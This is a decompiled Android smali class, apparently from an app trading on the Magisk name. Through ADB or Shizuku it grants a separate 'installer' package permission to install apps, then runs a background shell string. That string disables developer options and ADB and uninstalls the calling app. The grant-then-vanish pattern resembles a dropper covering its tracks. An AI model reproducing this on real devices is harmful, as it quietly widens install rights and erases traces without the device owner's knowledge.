.class Lcom/x4d/magisk/Handover$1;
.super Ljava/lang/Thread;
.source "Handover.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/x4d/magisk/Handover;->removeSelf(Landroid/app/Activity;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$a:Landroid/app/Activity;

.field final synthetic val$app:Landroid/content/Context;


# direct methods
.method constructor <init>(Landroid/content/Context;Landroid/app/Activity;)V
    .locals 0

    .prologue
    .line 72
    iput-object p1, p0, Lcom/x4d/magisk/Handover$1;->val$app:Landroid/content/Context;

    iput-object p2, p0, Lcom/x4d/magisk/Handover$1;->val$a:Landroid/app/Activity;

    invoke-direct {p0}, Ljava/lang/Thread;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 5

    .prologue
    const/4 v4, 0x2

    .line 75
    :try_start_0
    iget-object v0, p0, Lcom/x4d/magisk/Handover$1;->val$app:Landroid/content/Context;

    invoke-static {v0}, Lcom/x4d/magisk/Perms;->save(Landroid/content/Context;)V

    .line 76
    const/4 v0, 0x1

    sput-boolean v0, Lcom/x4d/magisk/DevAuto;->manualOff:Z

    .line 77
    invoke-static {}, Lcom/x4d/magisk/RootShell;->probeBlocking()Z

    .line 79
    iget-object v0, p0, Lcom/x4d/magisk/Handover$1;->val$app:Landroid/content/Context;

    invoke-static {v0}, Lcom/x4d/magisk/DevAuto;->can(Landroid/content/Context;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 80
    iget-object v0, p0, Lcom/x4d/magisk/Handover$1;->val$app:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "adb_allowed_connection_time"

    const-wide/16 v2, 0x0

    invoke-static {v0, v1, v2, v3}, Landroid/provider/Settings$Global;->putLong(Landroid/content/ContentResolver;Ljava/lang/String;J)Z

    .line 83
    :cond_0
    invoke-static {}, Lcom/x4d/magisk/ShizukuHelper;->state()I
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_1

    move-result v0

    if-eq v0, v4, :cond_1

    .line 84
    :try_start_1
    invoke-static {}, Lcom/x4d/magisk/Adb;->connect()Z
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    .line 86
    :cond_1
    :goto_0
    :try_start_2
    invoke-static {}, Lcom/x4d/magisk/ShizukuHelper;->state()I

    move-result v0

    if-ne v0, v4, :cond_2

    .line 87
    invoke-static {}, Landroid/os/Process;->myUid()I

    move-result v0

    const v1, 0x186a0

    div-int/2addr v0, v1

    .line 90
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "appops set com.x4d.magisk.installer REQUEST_INSTALL_PACKAGES allow; setsid nohup sh -c \'settings put global development_settings_enabled 0; settings put global adb_wifi_enabled 0; pm uninstall -k --user "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    iget-object v1, p0, Lcom/x4d/magisk/Handover$1;->val$app:Landroid/content/Context;

    .line 93
    invoke-virtual {v1}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " && settings put global adb_enabled 0\' >/dev/null 2>&1 &"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 90
    invoke-static {v0}, Lcom/x4d/magisk/ShizukuHelper;->exec(Ljava/lang/String;)Ljava/lang/String;

    .line 95
    const-wide/16 v0, 0x1f40

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_1

    .line 100
    :cond_2
    :goto_1
    iget-object v0, p0, Lcom/x4d/magisk/Handover$1;->val$a:Landroid/app/Activity;

    new-instance v1, Lcom/x4d/magisk/Handover$1$1;

    invoke-direct {v1, p0}, Lcom/x4d/magisk/Handover$1$1;-><init>(Lcom/x4d/magisk/Handover$1;)V

    invoke-virtual {v0, v1}, Landroid/app/Activity;->runOnUiThread(Ljava/lang/Runnable;)V

    .line 116
    return-void

    .line 84
    :catch_0
    move-exception v0

    goto :goto_0

    .line 97
    :catch_1
    move-exception v0

    goto :goto_1
.end method
